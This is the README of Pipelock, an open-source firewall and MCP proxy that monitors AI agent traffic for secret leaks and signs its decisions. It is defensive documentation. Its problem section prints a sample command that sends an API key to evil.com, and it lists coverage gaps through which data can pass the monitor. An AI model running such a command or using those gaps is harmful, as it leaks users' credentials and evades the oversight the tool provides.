<p align="center">
  <img src="assets/pipelock-lockup.svg" alt="Pipelock" width="465">
</p>

<h1 align="center">Pipelock: open source AI agent firewall and MCP proxy</h1>

<p align="center">
  <strong>Open-source AI agent firewall for <a href="https://pipelab.org/learn/verifiable-egress-control/">Verifiable Egress Control</a>.</strong>
</p>

<p align="center">
  <a href="https://github.com/pipelab-org/pipelock/actions/workflows/ci.yaml"><img alt="CI" src="https://github.com/pipelab-org/pipelock/actions/workflows/ci.yaml/badge.svg"></a>
  <a href="https://github.com/pipelab-org/pipelock/actions/workflows/security.yaml"><img alt="Security" src="https://github.com/pipelab-org/pipelock/actions/workflows/security.yaml/badge.svg"></a>
  <a href="https://github.com/pipelab-org/pipelock/actions/workflows/continuous-gauntlet.yaml"><img alt="Gauntlet exam" src="https://github.com/pipelab-org/pipelock/actions/workflows/continuous-gauntlet.yaml/badge.svg"></a>
  <a href="go.mod"><img alt="Go 1.26+" src="https://img.shields.io/github/go-mod/go-version/pipelab-org/pipelock?logo=go&label=Go"></a>
  <a href="https://github.com/pipelab-org/pipelock/releases"><img alt="Release" src="https://img.shields.io/github/v/release/pipelab-org/pipelock"></a>
</p>

<p align="center">
  <a href="https://scorecard.dev/viewer/?uri=github.com/pipelab-org/pipelock"><img alt="OpenSSF Scorecard" src="https://api.scorecard.dev/projects/github.com/pipelab-org/pipelock/badge"></a>
  <a href="https://www.bestpractices.dev/projects/11948"><img alt="OpenSSF Best Practices" src="https://www.bestpractices.dev/projects/11948/badge"></a>
  <a href="https://codecov.io/gh/pipelab-org/pipelock"><img alt="codecov" src="https://codecov.io/gh/pipelab-org/pipelock/graph/badge.svg"></a>
  <a href="https://github.com/pipelab-org/pipelock/blob/main/.github/workflows/ci.yaml#L21-L35"><img alt="pipelock self-scanned" src="https://img.shields.io/badge/pipelock-self--scanned-00FFC8?style=flat&labelColor=1A1A2E&logo=data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHZpZXdCb3g9IjAgMCAxNCAxNCI+PHBhdGggZmlsbD0iIzAwRkZDOCIgZmlsbC1ydWxlPSJldmVub2RkIiBjbGlwLXJ1bGU9ImV2ZW5vZGQiIGQ9Ik03IDAuNWMtMS45MyAwLTMuNSAxLjY2LTMuNSAzLjd2MS4zSDNjLS44MyAwLTEuNSAuNjctMS41IDEuNXY2YzAgLjgzLjY3IDEuNSAxLjUgMS41aDhjLjgzIDAgMS41LS42NyAxLjUtMS41VjdjMC0uODMtLjY3LTEuNS0xLjUtMS41aC0uNVY0LjJjMC0yLjA0LTEuNTctMy43LTMuNS0zLjdabS0yIDVWNC4yYzAtMS40OSAxLjEyLTIuNyAyLjUtMi43czIuNSAxLjIxIDIuNSAyLjd2MS4zSDVaTTIuNSA1aDJ2MS4yaC0yVjVabTcgMGgydjEuMmgtMlY1Wk03IDguMmMtLjY5IDAtMS4yNS41Ni0xLjI1IDEuMjUgMCAuNDQuMjMuODMuNTcgMS4wNXYxLjVoMS4zNnYtMS41Yy4zNC0uMjIuNTctLjYxLjU3LTEuMDUgMC0uNjktLjU2LTEuMjUtMS4yNS0xLjI1WiIvPjwvc3ZnPgo="></a>
</p>

<p align="center">
  <a href="LICENSE"><img alt="Core Apache 2.0" src="https://img.shields.io/badge/Core-Apache_2.0-blue.svg"></a>
  <a href="enterprise/LICENSE"><img alt="Enterprise ELv2" src="https://img.shields.io/badge/Enterprise-ELv2-orange.svg"></a>
  <a href="https://landscape.cncf.io/?item=provisioning--security-compliance--pipelock"><img alt="CNCF Landscape: Security &amp; Compliance" src="https://img.shields.io/badge/CNCF%20Landscape-Security%20%26%20Compliance-1a73e8?logo=cncf&logoColor=white"></a>
  <a href="https://discord.gg/badNfhGKTc"><img alt="Discord" src="https://img.shields.io/badge/Discord-Join%20the%20community-5865F2?logo=discord&logoColor=white"></a>
</p>

<div align="center">
  <img src="assets/demo.gif" alt="Pipelock blocking a live secret-exfiltration attempt from an AI agent" width="900">
</div>

Pipelock sits between AI agents and the network. Pipelock checks agent traffic routed through it for secret leaks, blocked destinations and tool rules you set. Linux containment adds host restrictions when configured. Pipelock limits what an agent that was tricked can leak or reach. It doesn't detect prompt injection in general. Pipelock checks readable outgoing traffic for secret leaks and applies destination checks when it opens connections. It also checks MCP tool results and supported event streams for secrets. Ordinary web response bodies aren't checked for secrets. The MCP proxy and MCP listener check for changed tools and lookalike names and apply built-in tool policy by default. Chain detection follows your MCP settings. Without TLS interception, CONNECT checks cover the destination and handshake, and the encrypted contents stay opaque. Configured MCP upstreams are an exception to private-address SSRF blocking: local/private servers are allowed, but cloud metadata endpoints remain blocked. Opt-in phrase rules are described in [upgrading wording rules](docs/guides/upgrading-wording-rules.md).

Pipelock emits mediator-signed [action receipts](https://pipelab.org/learn/action-receipt-spec/) over content-aware boundary decisions, so a reviewer can verify what Pipelock decided outside the agent runtime. The public [agent-egress-bench](https://github.com/pipelab-org/agent-egress-bench) corpus exercises the detections. The [Gauntlet](https://github.com/pipelab-org/pipelock/actions/workflows/continuous-gauntlet.yaml) workflow is the product's scheduled candidate exam against a pinned corpus commit; it does not auto-publish a public score. Learn more: [Open-source AI firewall](https://pipelab.org/learn/open-source-ai-firewall/).

**Works with:** Claude Code · OpenAI Codex · Cline · OpenCode · Pi · Zed · Cursor · VS Code · JetBrains · OpenAI Agents SDK · Google ADK · AutoGen · CrewAI · LangGraph

<p align="center">
  <a href="#is-pipelock-what-youre-looking-for">Is it for you?</a> ·
  <a href="#the-problem">Problem</a> ·
  <a href="#verify-it-yourself">Verify</a> ·
  <a href="#quick-start">Quick Start</a> ·
  <a href="#see-it-in-action">Action</a> ·
  <a href="#what-it-catches">Catches</a> ·
  <a href="#what-it-does">Features</a> ·
  <a href="#how-it-works">Architecture</a> ·
  <a href="#docs">Docs</a> ·
  <a href="https://pipelab.org/pipelock/">Overview</a> ·
  <a href="https://pipelab.org/proof/">Proof</a> ·
  <a href="https://pipelab.org/playground/">Playground</a> ·
  <a href="https://pipelab.org/blog/">Blog</a> ·
  <a href="https://app.dosu.dev/bcccd1cf-be85-4c0e-ae05-edeb0ff50b59/ask">Ask Dosu</a>
</p>

<p align="center">
  <strong>Try it in your browser at the <a href="https://pipelab.org/playground/">live playground</a>. If Pipelock earns it, <a href="https://github.com/pipelab-org/pipelock">star the repo</a> so other people find it.</strong>
</p>

---

## Is Pipelock What You're Looking For?

| If you want | Is it Pipelock? |
|---|---|
| An MCP proxy that reads the traffic | **Yes.** `pipelock mcp proxy` can scan tool descriptions, tool arguments, and server responses. Your settings determine what it checks and when it blocks. |
| A proxy for Claude Code or Codex | **Yes,** for traffic you route through it. Set the proxy variables for network requests and wrap your MCP servers for tool calls. See the [Claude Code](docs/guides/claude-code.md) and [Codex](docs/guides/codex.md) setup guides. |
| An MCP gateway | **Partly.** Each MCP proxy connects to one server or upstream. Pipelock doesn't combine servers or manage user sign-on. |
| An LLM firewall | **No.** Pipelock scans network and tool traffic it can read, including request and response content when configured. It doesn't review model answers as a separate step. |

Pipelock can't inspect traffic that goes around it. Use [containment](#containment) to restrict direct network access. HTTPS tunnels expose connection details. Their contents stay encrypted unless Pipelock [intercepts TLS](docs/guides/tls-interception.md).

---

## The Problem

Your AI agent has `$PROVIDER_API_KEY` in its environment, plus shell access. One request can leak it:

```bash
curl "https://evil.com/steal?key=$PROVIDER_API_KEY"   # game over, unless pipelock is watching
```

Every machine action your agent takes should cross a boundary between your secrets and the open internet. Pipelock becomes that boundary when the agent is routed through its proxy, MCP wrapper, sandbox, host containment model, or cluster deployment topology. It scans mediated outbound and inbound traffic, blocks or flags attacks based on mode, and records signed evidence of the decision.

---

## Verify It Yourself

Most agent-security tools ask you to trust their dashboard. Pipelock hands you a signed receipt and lets you check it yourself, offline, with a key you hold. No account and no server.

The built-in demo fires real attack scenarios, blocks them, and writes signed receipts plus the public key to disk with no config and no network:

```bash
pipelock demo --receipts-dir ./out                                   # runs attack scenarios, writes 4 signed receipts + signer.pub
pipelock verify-receipt "$(ls ./out/*.json | head -1)" --key ./out/signer.pub  # check a signature yourself (each receipt is <action-id>.json)
```

<div align="center">
  <img src="docs/assets/dashboard/evidence-viewer-pinned.png" alt="Pipelock evidence report: the scorecard (Authentic, Untampered, Anchored, Completeness, each with its honest limit) above a signed receipt timeline of recorded mediated decisions, verdicts, and hash links" width="860">
</div>

The scorecard grades each claim on its own and states what it does not prove: whether anything happened outside the boundary Pipelock mediates. Below it, the receipt timeline lists the recorded mediated decisions with their verdicts and hash links. A receipt that is honest about its own limits beats a green checkmark that hides them.

The evidence viewer is free and needs no license. It reads a flight-recorder
session, which is what Pipelock writes while it runs, rather than the demo
receipts above:

```bash
pipelock init --output ./pipelock.yaml        # recorder directory, signing key, and audit.jsonl beside the config
pipelock run --config ./pipelock.yaml         # record while your agent works
pipelock evidence view --receipt-dir ./recorder --out report.html   # static offline report, no server
pipelock evidence serve --receipt-dir ./recorder                    # same report, served read-only
```

Two honesty notes, stated up front. The demo signs with an ephemeral key it prints for the run, which proves the receipts are self-consistent rather than tied to a named identity. The public Pipelock playground is a separate path that verifies against a key Pipelock publishes. And the operator running Pipelock holds the signing key, so a receipt proves what the boundary decided and that the key holder signed it, not that the operator is honest. `pipelock anchor receipts` records receipt-chain checkpoints to a local backend or a Rekor transparency log for later audit, and operator-independent verification against that anchor is still being proven end to end.

The full argument for why proof beats promises is in [demonstration over attestation](docs/security/demonstration-over-attestation.md).

---

## Quick Start

These examples target v3.10.0. For an existing deployment, read the [3.10 upgrade notes](CHANGELOG.md#breaking-changes--upgrade-notes-for-310) before changing the binary or configuration.

**Prebuilt releases:** Download the archive for your OS and architecture from [GitHub Releases](https://github.com/pipelab-org/pipelock/releases) and [verify release integrity](#verify-release-integrity) before installing. Release binaries include the public keyring needed by [`pipelock update`](docs/cli/update.md) to verify signed release manifests.

**Source builds:** The commands below build the Community edition. By default, `make build` and `make install` don't embed the release-verification keyring, so `pipelock update` can't install updates from these builds. To upgrade, rebuild from source or install a verified prebuilt release.

`make install` runs `go install`, placing `pipelock` in `GOBIN` when set or in the `bin` directory under the first `GOPATH` entry (`go env GOPATH`); add that directory to your `PATH` before running `pipelock`.

```bash
# Build the current release from source (Community edition, Go 1.26+)
git clone --branch v3.10.0 --depth 1 https://github.com/pipelab-org/pipelock.git
make -C pipelock install

# Discover local agent integrations and save a config
pipelock init --output ./pipelock.yaml

# Test the scanner
pipelock check --config ./pipelock.yaml --url "https://api.vendor.example/?k=$(printf '%s%s' 'AKIA' 'IOSFODNN7EXAMPLE')"  # blocked: AWS Access ID
pipelock check --config ./pipelock.yaml --url "https://docs.python.org/3/"                # allowed

# Start Pipelock and leave it running
pipelock run --config ./pipelock.yaml

# In a second window, start your agent through it
pipelock exec --config ./pipelock.yaml -- YOUR-AGENT

# Find a blocked request's request_id in audit.jsonl, then explain it
pipelock explain event REQUEST-ID --config ./pipelock.yaml
```

By default Pipelock checks only the site name on HTTPS connections, not what is sent or received inside them. To check content too, run `pipelock tls init`, then change `enabled: false` to `enabled: true` under `tls_interception:` in `pipelock.yaml`, and restart Pipelock. `pipelock exec` offers the new certificate authority to the program it starts. A program that ignores that setting may fail to open HTTPS sites. None of this changes your system trust store. See the [v3.10.0 TLS interception guide](https://github.com/pipelab-org/pipelock/blob/v3.10.0/docs/guides/tls-interception.md).

<details>
<summary>Other install methods</summary>

```bash
# Download a binary
# See https://github.com/pipelab-org/pipelock/releases

# Docker
docker pull ghcr.io/pipelab-org/pipelock:3.10.0

# Homebrew on macOS
brew install luckyPipewrench/tap/pipelock
```

</details>

### Verify release integrity

Use GitHub CLI v2.102.0 or later for attestation verification; this release fixes a [workflow signer-matching vulnerability](https://github.com/cli/cli/security/advisories/GHSA-wjmr-j3rp-mh2g).

```bash
gh attestation verify pipelock_3.10.0_linux_amd64.tar.gz --repo pipelab-org/pipelock --signer-workflow pipelab-org/pipelock/.github/workflows/release.yaml
gh attestation verify oci://ghcr.io/pipelab-org/pipelock:3.10.0 --repo pipelab-org/pipelock --signer-workflow pipelab-org/pipelock/.github/workflows/release.yaml
# Helm chart, attested from 3.6.0 on:
gh attestation verify oci://ghcr.io/pipelab-org/charts/pipelock:3.10.0 --repo pipelab-org/pipelock --signer-workflow pipelab-org/pipelock/.github/workflows/release.yaml
```

To check Pipelock's own release signature instead, use [`scripts/verify-release.sh`](scripts/verify-release.sh) from a checkout you trust. It needs `openssl` 3 and `jq`, and takes the public keys from that checkout. See [checking a release by hand](docs/security/self-update-signing-custody.md#checking-a-release-by-hand).

Release workflows publish SLSA provenance, CycloneDX SBOMs, checksums, and signed container images, and (from 3.6.0) an attested Helm chart. Source builds made with `make build` or `make install` produce a Community-only binary; pre-built release artifacts include paid-tier code that activates with a valid license key.

---

## See It In Action

The Pro/Enterprise operator dashboard (`pipelock dashboard serve`) is a read-only console over signed evidence. It supports token, OIDC, or mTLS authentication; bounded RBAC permissions; redacted metadata views; raw-view elevation; exemption lifecycle records; backup and restore; coverage certificates; and fleet views. It is present in enterprise-tagged builds and release artifacts with the required license feature.

The free single-session evidence viewer shown above is separate. It needs no license and has no cross-agent enumeration.

<div align="center">
  <a href="https://youtu.be/WeoTRuiYy3s">
    <img src="docs/assets/dashboard/dashboard-overview.png" alt="Pipelock Operator Dashboard Overview page with per-agent activity, budgets, evidence coverage, trust status, and fleet status. Click to watch the 80-second walkthrough." width="860">
  </a>
  <br>
  <sub>The Overview page. Click to watch the 80-second dashboard walkthrough.</sub>
</div>

<details>
<summary>Dashboard gallery</summary>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-evidence.png" alt="Pipelock dashboard Evidence view with receipt scorecard and decision timeline" width="860">
</div>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-agents.png" alt="Pipelock dashboard Agents view with per-agent evidence rollups" width="860">
</div>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-budgets.png" alt="Pipelock dashboard Budgets view with per-agent budget pressure" width="860">
</div>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-fleet.png" alt="Pipelock dashboard Fleet view with follower runtime and applied-state status" width="860">
</div>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-workbench.png" alt="Pipelock dashboard Workbench view for signed Conductor action review" width="860">
</div>

<div align="center">
  <img src="docs/assets/dashboard/dashboard-incident.png" alt="Pipelock dashboard Incident view with decision correlation and replay divergence" width="860">
</div>

</details>

<details>
<summary>Free reports and monitoring</summary>

`pipelock report --input events.jsonl` generates HTML, JSON, or signed bundle reports with risk rating, timeline, event categories, and an evidence appendix. The free Prometheus and Grafana path monitors one Pipelock instance and is distinct from the Enterprise Conductor fleet control plane.

<div align="center">
  <img src="examples/sample-report.png" alt="Pipelock Agent Egress Report showing risk rating, timeline, findings by category, and evidence appendix" width="520">
</div>

<div align="center">
  <img src="docs/assets/fleet-dashboard.jpg" alt="Pipelock Grafana fleet monitor showing traffic, security events, and WebSocket metrics for a single instance" width="520">
</div>

</details>

---

## What It Catches

<div align="center">

### Measured against a public, reproducible benchmark

[**agent-egress-bench**](https://github.com/pipelab-org/agent-egress-bench) runs a corpus of agent-exfiltration attacks, including attacks that try to trick the agent, against Pipelock or against any other tool. The numbers come from a run anyone can repeat, not a claim.

[**See the live results**](https://pipelab.org/gauntlet/results/) · [**Run it yourself**](https://github.com/pipelab-org/agent-egress-bench)

</div>

Pipelock runs in three modes:

| Mode | Security | Web Browsing | Use Case |
|------|----------|--------------|----------|
| **strict** | Allowlist-only | None | Regulated industries, high-security |
| **balanced** | URL DLP and entropy checks; body policy varies | Via fetch or forward proxy | Most developers (default) |
| **audit** | Ordinary policy warns with `enforce: false`; core floors can block | Via fetch or forward proxy, with core destination checks | Evaluate policy with core protection active |

The table describes the shipped presets for traffic Pipelock can inspect. `mode: audit` alone doesn't turn off enforcement; the `audit` preset also sets `enforce: false`.

For agents running uncensored or abliterated models, the [`hostile-model` preset](configs/hostile-model.yaml) layers defenses on strict mode: aggressive entropy thresholds, blanket network-tool blocking, session binding, cross-request exfiltration detection, and a pre-configured kill switch. `pipelock audit` recommends this preset when it detects known guardrail-removal toolchains through dependency signals.

| Attack Vector | Strict | Balanced | Audit |
|---------------|--------|----------|-------|
| Secret in request body | Blocks unlisted hosts; scans allowed hosts | Core credentials block; other matches follow body policy | Core credentials block; ordinary findings warn |
| Secret in URL query params | Blocks unlisted hosts; scans allowed hosts | Blocks matching DLP; unrecognized data can pass | Core credentials block; other findings warn |
| Encoded data in URL | Blocks unlisted hosts; scans allowed hosts | Decoded DLP and entropy checks; limited coverage | Core matches block; other findings warn |
| DNS tunneling | Blocks unlisted hosts through the proxy | Limited DLP and entropy checks on hostnames | Core matches block; other findings warn |
| Chunked exfiltration | Blocks unlisted hosts; looks for a secret split across requests | A split secret can pass unless you turn on `cross_request_detection` | A split secret can pass; ordinary findings warn |
| Encrypted data in URL | Blocks unlisted hosts; scans allowed hosts | Entropy may block; some data passes | Ordinary findings warn |

HTTPS inside CONNECT requires [TLS interception](docs/guides/tls-interception.md) for content scanning. CONNECT passthrough doesn't expose URL paths, query values or bodies. Pipelock checks hostnames in proxied requests; direct DNS needs containment. Audit safety checks can still refuse traffic. See [coverage limits](docs/bypass-resistance.md).

Strict limits requests to allowlisted destinations; data can still leave through an approved service. Balanced catches matching secrets and some suspicious URLs, but formatless, encoded or split data can pass. The audit preset observes ordinary policy and retains safety blocks. With the sandbox enabled (`pipelock sandbox`) or host/cluster containment enforced, Pipelock adds an OS or deployment boundary. Direct egress still needs that boundary for tools that ignore proxy settings.

### Comparison

| | Pipelock | Scanners (agent-scan) | Sandboxes (srt) | Kernel agents (agentsh) |
|---|---|---|---|---|
| Secret exfiltration prevention | Destination limits and content checks; coverage varies | Partial (proxy mode) | Partial (domain-level) | Yes |
| DLP + entropy analysis | Yes | No | No | Partial |
| Prompt injection detection | Not in general; optional phrase rules match known wording | Yes | No | No |
| MCP scanning (bidirectional + tool drift) | Yes | Yes | No | No |
| WebSocket proxy (frame scanning) | Yes | No | No | No |
| MCP HTTP transport (Streamable HTTP) | Yes | No | No | No |
| Emergency kill switch (7 sources) | Yes | No | No | No |
| Tool call chain detection | Yes | No | No | No |
| Process sandbox (no Docker) | Yes | No | No | Yes (kernel-level) |
| Single binary, no runtime deps | Yes | No (Python) | No (npm) | No (kernel) |

Reference matrix: [docs/comparison.md](docs/comparison.md)

Canonical comparison hub: [AI runtime security comparison](https://pipelab.org/compare/)

<details>
<summary>OWASP Agentic Top 10 Coverage</summary>

| Threat | Coverage |
|--------|----------|
| ASI01 Agent Goal Hijack | **Partial:** tool policy and session taint limit what a tricked agent can do. Phrase rules are optional and don't detect prompt injection in general |
| ASI02 Tool Misuse | **Partial:** proxy as controlled tool, MCP scanning |
| ASI03 Identity & Privilege Abuse | **Strong:** capability separation + SSRF protection; configured MCP upstreams allow local/private servers but still block cloud metadata endpoints |
| ASI04 Supply Chain Vulnerabilities | **Partial:** integrity monitoring + MCP scanning |
| ASI05 Unexpected Code Execution | **Moderate:** tool policy, sandbox containment, fail-closed defaults |
| ASI06 Memory & Context Poisoning | **Partial:** session taint from where content came from. Phrase rules are optional and don't detect prompt injection in general |
| ASI07 Insecure Inter-Agent Communication | **Partial:** MCP/A2A scanning, agent ID, integrity, signing |
| ASI08 Cascading Failures | **Moderate:** fail-closed architecture, response size and time limits |
| ASI09 Human-Agent Trust Exploitation | **Partial:** kill switch, operator task grants, opt-in MCP defer, audit logging |
| ASI10 Rogue Agents | **Strong:** domain allowlist + capability separation |

Details, config examples, and gap analysis: [docs/owasp-mapping.md](docs/owasp-mapping.md)

</details>

---

## What It Does

Pipelock is an [AI egress proxy](https://pipelab.org/learn/ai-egress-proxy/) and [MCP security control](https://pipelab.org/learn/mcp-security/). It sits inline between your AI agent and the network, scans outbound and inbound traffic, and emits signed receipts plus mediation metadata for attestation outside the agent runtime. AARP/SVID workload-identity appraisal is verifier-side today: the proxy and MCP runtimes do not consume SVID evidence in live allow/deny decisions or bind receipt actor identity from an X.509-SVID.

### Detection And Scanning

- **Ordered URL scanner pipeline:** URL length and parsing checks, scheme validation, CRLF and path-traversal detection, allowlist and blocklist policy, immutable literal-IP SSRF and core-DLP floors, configured DLP, path, query and subdomain entropy analysis, nested URL destinations in query parameters, DNS SSRF and rebinding protection, per-domain rate limits, data budgets, and final context checks. DLP runs before DNS resolution, so secrets are caught before a DNS query leaves the proxy. See [docs/bypass-resistance.md](docs/bypass-resistance.md).
- **DLP:** 75 built-in patterns for API keys, tokens, credentials, cryptocurrency keys, environment secrets, and financial identifiers with checksum validation. BIP-39 seed phrase detection uses dictionary lookup, sliding windows, and SHA-256 checksum validation.
- **Response scanning:** your wording rules, plus 32 built-in phrase rules when you opt in, with 6-pass normalization for zero-width characters, homoglyphs, leetspeak, optional whitespace, vowel folding, base64, and hex. Actions are `block`, `strip`, or `warn` (legacy `ask` is deprecated and fails closed as `block`).
- **Wording policy:** the built-in phrase rules are off unless `prompt_injection_detection` asks for them. A missing section leaves your own rules on. `enabled: false` turns both off. See the [configuration contract](docs/configuration.md#prompt-injection-wording-detection) and [upgrading wording rules](docs/guides/upgrading-wording-rules.md).
- **Large JSON responses:** forward HTTP, intercepted HTTPS and reverse proxy paths can inspect oversized complete JSON within bounded memory budgets. This is explicitly partial field and adjacent-pair inspection, with its limits recorded in evidence. See [response scanning](docs/configuration.md#response-scanning).
- **Streaming SSE:** `text/event-stream` responses from LLM gateways and MCP HTTP/SSE flow token by token with per-event and rolling cross-event secret checks, and with wording rules when one is on. A blocked finding ends the stream; the [configuration reference](docs/configuration.md#a2a-scanning-v21) has the A2A rules. See [SSE streaming guide](docs/guides/sse-streaming.md).
- **Request body scanning:** headers and bodies are scanned before they leave the protected path across JSON, form data, raw text, reverse proxy requests, TLS-intercepted CONNECT traffic, and outbound WebSocket client frames.
- **Request redaction:** optional JSON rewriting replaces matched secret values with typed placeholders such as `<pl:aws-access-key:1>` across HTTP, WebSocket, and MCP `tools/call` arguments. Receipts record the active profile and per-class counts instead of plaintext secrets.
- **Address protection:** ETH, BTC, SOL, and BNB address validation catches lookalike destination swaps using prefix/suffix fingerprinting and an operator allowlist.
- **Explainable findings:** `pipelock explain <url>` (also `explain event <id>`, `explain mcp-response`, and `explain response` for a saved HTTP response body) prints the scanner, layer, matching rule, inspected surface, and the narrowest available config knob for a false positive. See [`docs/cli/explain.md`](docs/cli/explain.md).
- **Canary tokens:** `pipelock canary` generates honeytoken config. A synthetic secret showing up in outbound traffic proves an agent or something in its chain is exfiltrating environment variables. See [canary tokens](docs/guides/canary-tokens.md).
- **Skill-file scanning:** `pipelock skill-scan` inventories agent skill files, compares them to an operator-owned lock file, and flags source-to-sink combinations such as credential-to-network-sink or shell-to-write with line evidence before anything runs. See [`docs/cli/skill-scan.md`](docs/cli/skill-scan.md).

### MCP Security

Pipelock wraps MCP servers with bidirectional scanning:

```bash
# Wrap a local MCP server over stdio
pipelock mcp proxy --config pipelock.yaml -- npx -y @modelcontextprotocol/server-filesystem /tmp

# Bridge a stdio client to a remote Streamable HTTP server
pipelock mcp proxy --upstream http://localhost:8080/mcp

# Run the HTTP proxy and an MCP HTTP listener together
pipelock run --config pipelock.yaml --mcp-listen 127.0.0.1:8889 --mcp-upstream http://localhost:3000/mcp
```

- **Input scanning:** MCP client requests are checked for secret leaks and, when a wording rule is on, for those phrases in tool arguments.
- **Response scanning:** server responses are scanned before the agent sees them.
- **Tool poisoning:** `tools/list` definitions are checked for lookalike names, and for changes from the last definition the proxy accepted in this run. Built-in phrase rules for descriptions are opt-in.
- **Tool policy:** 30 built-in rules block destructive file deletes, credential access, reverse shells, persistence mechanisms, encoded command execution, and related high-risk tool calls before execution.
- **Tool call chains:** 10 built-in category-axis patterns detect reconnaissance, credential theft, data staging, persistence, exfiltration, and callback chains with configurable gap tolerance.
- **A2A inspection:** Google Agent-to-Agent protocol traffic is inspected on the forward and MCP paths; Pipelock is not a standalone A2A proxy.
- **Authenticated MCP HTTP listeners (v3.2.0):** non-loopback MCP listeners fail closed by default and require `--mcp-auth-token-file`, or an explicit `--mcp-allow-unauthenticated` for network-policy-isolated deployments. Tokenless loopback listeners reject DNS-rebound and wrong-port Host authorities and scrub listener credentials from headers.

### Containment

[`pipelock sandbox`](docs/cli/sandbox.md) starts one command on Linux with its own scanning proxy. You don't need to start `pipelock run` first. Linux uses Landlock and a private network namespace. On `linux/amd64` it also applies seccomp. Other Linux builds label the launch partial when the network namespace is active, and `--strict` refuses them.

If user namespaces are unavailable, an explicit [`--best-effort` override](docs/guides/sandbox.md) keeps Landlock and, on `linux/amd64`, seccomp. The launch is labelled `advisory-override`. Only cooperating clients use the proxy. Expiry limits new launches and doesn't stop a running command. If namespace creation succeeds but the local network interface can't start, the command still stops.

[`pipelock mcp proxy`](#mcp-security) checks messages between a client and one server. With `--sandbox` it also restricts the local server process it starts. On macOS that option uses a `sandbox-exec` profile. The HTTP/HTTPS sandbox bridge is Linux-only.

```bash
# Keep the config and its default audit log outside the sandbox workspace.
pipelock sandbox --config ../pipelock.yaml -- python agent.py
pipelock sandbox --best-effort \
  --best-effort-reason "container user namespaces disabled" \
  --best-effort-expiry 30m -- python agent.py
pipelock mcp proxy --sandbox --config pipelock.yaml -- npx server
```

For a managed Linux account with its own network, use [host containment](docs/contain-cli.md). File access depends on the configured filesystem policy and workspace grants. If you already run a proxy, [preview which service would change](docs/contain-cli.md#keeping-or-replacing-an-existing-proxy) before installing.

```bash
# Needs root, certutil (libnss3-tools on Debian/Ubuntu), and an agent CLI
# such as claude already installed in /usr/local/bin.
# Use a config under your home so install can migrate its audit and receipt paths.
config_file="$HOME/.config/pipelock/pipelock.yaml"
pipelock init --output "$config_file"
sudo "$(command -v pipelock)" contain install --config "$config_file" --dry-run
sudo "$(command -v pipelock)" contain install --config "$config_file"
sudo /usr/local/bin/pipelock contain verify
sudo /usr/local/bin/pipelock contain run -- claude
```

Run the tool through `contain run` or its installed wrapper to use the managed network. Other programs keep their existing access. [Which process makes the request?](docs/guides/transport-modes.md#which-process-makes-the-request) shows how this works when an assistant asks another program to download a report.

### Evidence And Receipts

The released 3.7.0 binary completed **1,000,000 requests with zero missing receipt records**, and its eight-chain signed group verified `GROUP_VALID`. It sustained 333 requests/s with required receipts on a 6-core/12-thread i7-10750H under an 8-CPU quota. Request and record counts differ because each action can produce several evidence records. See the [measured workload and detection limits](docs/benchmarks.md#million-request-receipt-run); this is a workload result, not a capacity guarantee.

- **Flight recorder:** per-writer hash-chained JSONL evidence with Ed25519-signed checkpoints and DLP redaction. `pipelock init` provisions a recorder directory and signing key for stock installs. Recording needs a directory, and because checkpoint signing is on by default it also needs a signing key; set `sign_checkpoints: false` for an explicitly unsigned hash-chained recorder. Use `pipelock evidence doctor DIR` to detect structural damage in an evidence directory. See [Flight Recorder](docs/guides/flight-recorder.md).
- **Action receipts:** signed records emitted for mediated actions, carrying verdict, policy hash, transport, and scanner layer. Blocks produce receipts; allow-path receipt enforcement requires `flight_recorder.require_receipts`. Verify with `pipelock verify-receipt --key <signer.pub>`. Unpinned runs are structural-only and exit non-zero unless `--allow-unpinned` is passed.
- **Mediation envelope:** RFC 8941 sideband metadata on forwarded HTTP requests and MCP `_meta`, with action type, verdict, actor identity, policy hash, taint context, and receipt correlation ID. See [federation guide](docs/guides/federation.md).
- **Receipt conformance:** four independent cross-language verifier implementations
  (Go, TypeScript, Rust, and Python) run against one shared
  [conformance corpus](sdk/conformance/), including malformed and forgeable
  inputs such as duplicate keys, integer overflow, and unpaired surrogates. A
  browser wasm surface reuses the Go verifier implementation. AARP/SVID
  appraisal remains an offline verifier profile, not runtime identity
  enforcement.
- **Anchors:** `pipelock anchor receipts` records receipt-chain checkpoints to a local backend or Rekor. Rekor anchoring is proof material for later audit; Rekor verification requires pinned log keys and the end-to-end operator-independence path is still being proven.
- **Posture capsule:** `pipelock posture emit` and `pipelock posture verify` produce and check a signed snapshot of a deployment's enforcement posture, with a CI gate and scoring model, so a reviewer can confirm the boundary was configured the way it claims.

### Fleet And Enterprise

- **Operator dashboard:** `pipelock dashboard serve` is a read-only console over signed evidence. Pro unlocks the Overview, Evidence, Exemptions, Agents, Budgets, and Trust & Keys views; Enterprise adds the Fleet, Workbench, and Incident views. See [`docs/cli/dashboard.md`](docs/cli/dashboard.md).
- **Free evidence viewer:** `pipelock evidence serve` and `pipelock evidence view` render one selected recorder session without a license or cross-agent enumeration. `pipelock evidence egress` shows, by destination, whether secrets found in outgoing traffic were blocked, redacted or sent, and says so when the evidence can't be verified. `pipelock evidence verify-cert` verifies Pro-issued coverage certificates offline.
- **Conductor:** Enterprise fleet control plane for signed policy-bundle distribution, signed evidence sink (`pipelock fleet-sink`), enrollment, remote kill, rollback, dry-run, decision replay, and runtime/apply-state drift preflight over mTLS/SPIFFE. Followers enforce locally; the default stale-policy mode engages an independent deny source after its grace window, while the documented `continue_last_known_good` override weakens that posture. Conductor holds no agent secrets. See the [Conductor guide](docs/guides/conductor.md).
- **Legal hold:** `pipelock dashboard legal-hold add/list/release` manages preservation holds as compliance metadata kept outside the dashboard's HTTP authority, so a compromised dashboard can read holds but never forge or delete them.
- **Behavioral baseline:** profile-then-lock for MCP tool behavior with `pipelock baseline list/show/ratify/forget` for operator approval and relearning. See [`docs/cli/baseline.md`](docs/cli/baseline.md).

### Operability

